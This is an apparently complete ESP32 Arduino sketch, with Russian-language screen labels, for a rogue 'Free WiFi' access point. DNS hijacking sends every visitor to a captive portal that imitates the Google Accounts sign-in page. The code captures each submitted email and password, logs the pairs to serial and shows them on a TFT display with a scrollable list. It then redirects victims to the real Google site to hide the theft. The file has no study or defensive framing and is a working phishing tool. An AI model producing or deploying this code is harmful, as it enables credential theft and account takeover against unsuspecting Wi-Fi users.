#include <Arduino.h>
#include <WiFi.h>
#include <AsyncTCP.h>
#include <ESPAsyncWebServer.h>
#include <TFT_eSPI.h>
#include <DNSServer.h>
#include <vector>

const char PORTAL_HTML[] PROGMEM = R"HTML(
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Sign in - Google Accounts</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:Roboto,Arial,sans-serif;background:#fff;
       display:flex;align-items:center;justify-content:center;min-height:100vh}
  .card{width:100%;max-width:400px;padding:48px 40px 36px;
        border:1px solid #dadce0;border-radius:8px}
  .logo{text-align:center;margin-bottom:16px}
  h1{font-size:24px;font-weight:400;text-align:center;margin-bottom:8px}
  .sub{text-align:center;font-size:14px;margin-bottom:32px}
  input{width:100%;padding:13px 15px;font-size:16px;
        border:1px solid #dadce0;border-radius:4px;margin-bottom:16px}
  input:focus{outline:none;border-color:#1a73e8;border-width:2px;padding:12px 14px}
  .row{display:flex;justify-content:space-between;align-items:center;margin-top:8px}
  .row a{color:#1a73e8;font-size:14px;text-decoration:none;font-weight:500}
  button{background:#1a73e8;color:#fff;border:none;padding:10px 24px;
         border-radius:4px;font-size:14px;font-weight:500;cursor:pointer}
  button:hover{background:#1765cc}
  .foot{margin-top:48px;display:flex;justify-content:space-between;
        font-size:12px;color:#5f6368}
  .foot a{color:#5f6368;text-decoration:none}
</style>
</head>
<body>
<form class="card" method="POST" action="/login">
  <div class="logo">
    <svg width="48" height="48" viewBox="0 0 48 48">
      <path fill="#4285F4" d="M45.1 24.5c0-1.6-.1-3.1-.4-4.5H24v8.5h11.8c-.5 2.7-2 5-4.4 6.6v5.5h7.1c4.1-3.8 6.6-9.4 6.6-16.1z"/>
      <path fill="#34A853" d="M24 46c5.9 0 10.9-2 14.5-5.4l-7.1-5.5c-2 1.3-4.5 2.1-7.4 2.1-5.7 0-10.5-3.8-12.2-9H4.5v5.7C8.1 41 15.5 46 24 46z"/>
      <path fill="#FBBC05" d="M11.8 28.2c-.4-1.3-.7-2.7-.7-4.2s.3-2.9.7-4.2v-5.7H4.5C3.1 17 2.3 20.4 2.3 24s.8 7 2.2 9.9l7.3-5.7z"/>
      <path fill="#EA4335" d="M24 10.7c3.2 0 6.1 1.1 8.4 3.3l6.3-6.3C34.9 4.1 29.9 2 24 2 15.5 2 8.1 7 4.5 14.1l7.3 5.7c1.7-5.2 6.5-9.1 12.2-9.1z"/>
    </svg>
  </div>
  <h1>Sign in</h1>
  <p class="sub">with your Google Account to continue</p>
  <input type="email" name="email" placeholder="Email or phone" required autofocus>
  <input type="password" name="password" placeholder="Enter your password" required>
  <div class="row">
    <a href="#">Forgot password?</a>
    <button type="submit">Next</button>
  </div>
  <div class="foot">
    <a href="#">English (US)</a>
    <span>Help · Privacy · Terms</span>
  </div>
</form>
</body>
</html>
)HTML";

TFT_eSPI tft = TFT_eSPI();

#define ENC_A 4
#define ENC_B 5
#define ENC_SW 0

volatile int encPos = 0;
volatile int encLast = 0;
volatile bool encBtnFlag = false;
unsigned long lastBtnMs = 0;

void IRAM_ATTR encISR() {
  int a = digitalRead(ENC_A);
  int b = digitalRead(ENC_B);
  if (a != encLast) {
    if (a != b) encPos++; else encPos--;
    encLast = a;
  }
}

void IRAM_ATTR btnISR() {
  unsigned long now = millis();
  if (now - lastBtnMs > 250) {
    encBtnFlag = true;
    lastBtnMs = now;
  }
}

const char* AP_SSID = "Free WiFi";
const char* AP_PASS = "12345678";
IPAddress apIP(192, 168, 4, 1);

DNSServer dns;
AsyncWebServer server(80);

struct Cred { String email, pass; unsigned long ts; };
std::vector<Cred> creds;
int hits = 0;
int menuSel = 0;
int credScroll = 0;

const int MENU_ITEMS = 3;
const char* menuNames[MENU_ITEMS] = {"Статус", "Логи", "Стоп AP"};

String urlDecode(String s) {
  s.replace("+", " ");
  String out;
  for (int i = 0; i < s.length(); i++) {
    if (s[i] == '%' && i + 2 < s.length()) {
      char c = strtol(s.substring(i+1, i+3).c_str(), NULL, 16);
      out += c; i += 2;
    } else out += s[i];
  }
  return out;
}

void drawHeader(const char* title) {
  tft.fillRect(0, 0, 170, 24, TFT_NAVY);
  tft.setTextColor(TFT_WHITE, TFT_NAVY);
  tft.setTextDatum(MC_DATUM);
  tft.drawString(title, 85, 12, 2);
}

void drawStatus() {
  tft.fillScreen(TFT_BLACK);
  drawHeader("СТАТУС");
  tft.setTextDatum(TL_DATUM);
  tft.setTextColor(TFT_GREEN, TFT_BLACK);
  tft.setCursor(6, 34);
  tft.printf("AP: %s\n", AP_SSID);
  tft.printf("IP: %s\n", WiFi.softAPIP().toString().c_str());
  tft.setTextColor(TFT_YELLOW, TFT_BLACK);
  tft.printf("Клиентов: %d\n", WiFi.softAPgetStationNum());
  tft.setTextColor(TFT_ORANGE, TFT_BLACK);
  tft.printf("Захватов: %d\n", hits);
  tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
  tft.setCursor(6, 290);
  tft.print("кнопка = меню");
}

void drawLogs() {
  tft.fillScreen(TFT_BLACK);
  drawHeader("ЛОГИ");
  tft.setTextDatum(TL_DATUM);
  tft.setTextColor(TFT_WHITE, TFT_BLACK);
  if (creds.empty()) {
    tft.setCursor(6, 40);
    tft.print("пусто");
  } else {
    int start = credScroll;
    int shown = 0;
    for (int i = start; i < (int)creds.size() && shown < 11; i++, shown++) {
      tft.setCursor(6, 30 + shown * 22);
      tft.setTextColor(TFT_CYAN, TFT_BLACK);
      tft.printf("%d. %s", i + 1, creds[i].email.c_str());
      tft.setCursor(6, 40 + shown * 22);
      tft.setTextColor(TFT_MAGENTA, TFT_BLACK);
      tft.printf("   %s", creds[i].pass.c_str());
    }
  }
  tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
  tft.setCursor(6, 295);
  tft.print("крути = скролл, кнопка = назад");
}

void drawMenu() {
  tft.fillScreen(TFT_BLACK);
  drawHeader("МЕНЮ");
  tft.setTextDatum(TL_DATUM);
  for (int i = 0; i < MENU_ITEMS; i++) {
    tft.setCursor(10, 50 + i * 40);
    if (i == menuSel) {
      tft.fillRect(0, 42 + i * 40, 170, 34, TFT_DARKGREEN);
      tft.setTextColor(TFT_WHITE, TFT_DARKGREEN);
      tft.printf("> %s", menuNames[i]);
    } else {
      tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
      tft.printf("  %s", menuNames[i]);
    }
  }
}

enum Screen { SCR_STATUS, SCR_MENU, SCR_LOGS };
Screen screen = SCR_STATUS;
int lastEnc = 0;

void setup() {
  Serial.begin(115200);

  pinMode(TFT_BL, OUTPUT);
  digitalWrite(TFT_BL, HIGH);

  tft.init();
  tft.setRotation(3);
  tft.fillScreen(TFT_BLACK);

  pinMode(ENC_A, INPUT_PULLUP);
  pinMode(ENC_B, INPUT_PULLUP);
  pinMode(ENC_SW, INPUT_PULLUP);
  encLast = digitalRead(ENC_A);
  attachInterrupt(digitalPinToInterrupt(ENC_A), encISR, CHANGE);
  attachInterrupt(digitalPinToInterrupt(ENC_SW), btnISR, FALLING);

  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(apIP, apIP, IPAddress(255,255,255,0));
  WiFi.softAP(AP_SSID, AP_PASS);
  dns.start(53, "*", apIP);

  server.on("/", HTTP_GET, [](AsyncWebServerRequest *r){
    r->send_P(200, "text/html", PORTAL_HTML);
  });

  server.on("/login", HTTP_POST, [](AsyncWebServerRequest *r){
    Cred c;
    c.email = urlDecode(r->getParam("email", true)->value());
    c.pass  = urlDecode(r->getParam("password", true)->value());
    c.ts    = millis();
    creds.push_back(c);
    hits++;
    Serial.printf("[CAP] %s : %s\n", c.email.c_str(), c.pass.c_str());
    r->redirect("https://accounts.google.com");
  });

  server.onNotFound([](AsyncWebServerRequest *r){
    r->send_P(200, "text/html", PORTAL_HTML);
  });

  server.begin();
  drawStatus();
}

void loop() {
  dns.processNextRequest();

  if (encBtnFlag) {
    encBtnFlag = false;
    if (screen == SCR_STATUS) screen = SCR_MENU;
    else if (screen == SCR_MENU) {
      if (menuSel == 0) screen = SCR_STATUS;
      else if (menuSel == 1) { screen = SCR_LOGS; credScroll = 0; }
      else if (menuSel == 2) {
        WiFi.softAPdisconnect(true);
        tft.fillScreen(TFT_BLACK);
        drawHeader("AP ВЫКЛ");
      }
    } else if (screen == SCR_LOGS) screen = SCR_MENU;
  }

  if (encPos != lastEnc) {
    int d = encPos - lastEnc;
    lastEnc = encPos;
    if (screen == SCR_MENU) {
      menuSel = (menuSel + d + MENU_ITEMS) % MENU_ITEMS;
      drawMenu();
    } else if (screen == SCR_LOGS) {
      credScroll += d;
      if (credScroll < 0) credScroll = 0;
      if (credScroll > (int)creds.size() - 1 && credScroll > 0)
        credScroll = creds.size() - 1;
      drawLogs();
    }
  }

  static unsigned long lastRefresh = 0;
  if (millis() - lastRefresh > 1000) {
    lastRefresh = millis();
    if (screen == SCR_STATUS) drawStatus();
    else if (screen == SCR_LOGS && !creds.empty()) drawLogs();
  }
}